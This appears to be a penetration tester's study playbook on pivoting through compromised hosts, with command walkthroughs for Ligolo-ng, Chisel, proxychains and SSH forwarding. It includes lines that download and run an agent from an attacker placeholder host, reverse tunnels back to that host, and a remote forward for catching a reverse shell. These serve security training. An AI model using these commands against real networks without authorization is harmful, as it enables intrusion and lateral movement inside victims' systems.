# 🚇 Playbook: Pivoting & Tunneling

> If you compromise a public-facing web server, how do you attack the internal database behind it? You pivot. This playbook covers network routing through compromised hosts.

---

## 1. Ligolo-ng (The Modern, Best Way)

Ligolo-ng is a true VPN-like tunnel. It is significantly faster and more stable than Chisel, and allows tools like `nmap` full TCP/UDP scanning without proxychains.

### Setup Attacker Machine (Linux)
```bash
# 1. Create a tun interface
sudo ip tuntap add user <YOUR_USER> mode tun ligolo
sudo ip link set ligolo up

# 2. Start the proxy server
./proxy -selfcert -laddr 0.0.0.0:11601
```

### Setup Target Machine
```bash
# Upload the agent (Windows or Linux) to the target machine
wget http://<ATTACKER_IP>/agent
chmod +x agent

# Connect back to attacker
./agent -connect <ATTACKER_IP>:11601 -ignore-cert
```

### Route the Traffic (Back on Attacker)
```bash
# In the ligolo proxy interface, select the session:
session
> 1

# Start the tunnel!
start

# Now, add a route to the internal network through the ligolo interface
sudo ip route add <INTERNAL_SUBNET>/24 dev ligolo
```
*Done! You can now ping, nmap, and run tools natively against the internal subnet from your attacker box.*

---

## 2. Chisel (The Reliable Classic)

Chisel creates SOCKS5 proxies over HTTP/WebSocket. It forces you to use `proxychains` for traffic.

### Setup Attacker Machine (Server)
```bash
# Start Chisel in reverse mode on port 8000
./chisel server -p 8000 --reverse
```

### Setup Target Machine (Client)
```bash
# Upload chisel to target, then connect back and open a SOCKS proxy on port 1080
./chisel client <ATTACKER_IP>:8000 R:1080:socks
```

### Proxychains Configuration
```bash
# Edit /etc/proxychains4.conf
sudo nano /etc/proxychains4.conf
# At the very bottom, add/ensure this is set:
socks5 127.0.0.1 1080

# Run tools through the proxy
proxychains nmap -sT -Pn -p- <INTERNAL_IP>
proxychains netexec smb <INTERNAL_IP>
```

---

## 3. SSH Port Forwarding

If you have SSH access to a dual-homed machine, SSH is all you need.

### Dynamic Port Forwarding (SOCKS Proxy)
Creates a SOCKS proxy allowing access to *any* internal port/IP.
```bash
# Open a SOCKS proxy on your local port 9050
ssh -D 9050 <USER>@<JUMP_HOST>
# Use proxychains as normal: socks4 127.0.0.1 9050
```

### Local Port Forwarding
Access a specific internal port directly on your localhost.
```bash
# Scenario: Jump host can see an internal database on 10.0.0.5:3306.
ssh -L 3306:10.0.0.5:3306 <USER>@<JUMP_HOST>

# Now interact with it as if it was on your own machine:
mysql -h 127.0.0.1 -u root -p
```

### Remote Port Forwarding
Expose your attacker listener to a target hidden deep in the network.
```bash
# Scenario: You want to catch a reverse shell on your port 4444, but the internal target can only reach the jump host.
ssh -R 4444:127.0.0.1:4444 <USER>@<JUMP_HOST>

# The internal target executes a shell pointing to the JUMP_HOST:4444, and it forwards to your ATTACKER:4444.
```

---

## 4. Double Pivoting (Inception)

If you need to pivot through TWO machines:
1. Setup Ligolo/Chisel on the first jump host as normal.
2. Port forward the *second* jump host's connection port through the first tunnel to your attacker box.
3. Catch the second tunnel.

> 📖 **Deep Dive:** [[Pivoting, Tunneling & Port Forwarding|My-Certifications-Cpts-Notes-Pivoting-Tunneling-And-Port-Forwarding]] · [[Ligolo-ng Notes|My-Certifications-Cpts-Notes-Ligolo-Ng]]
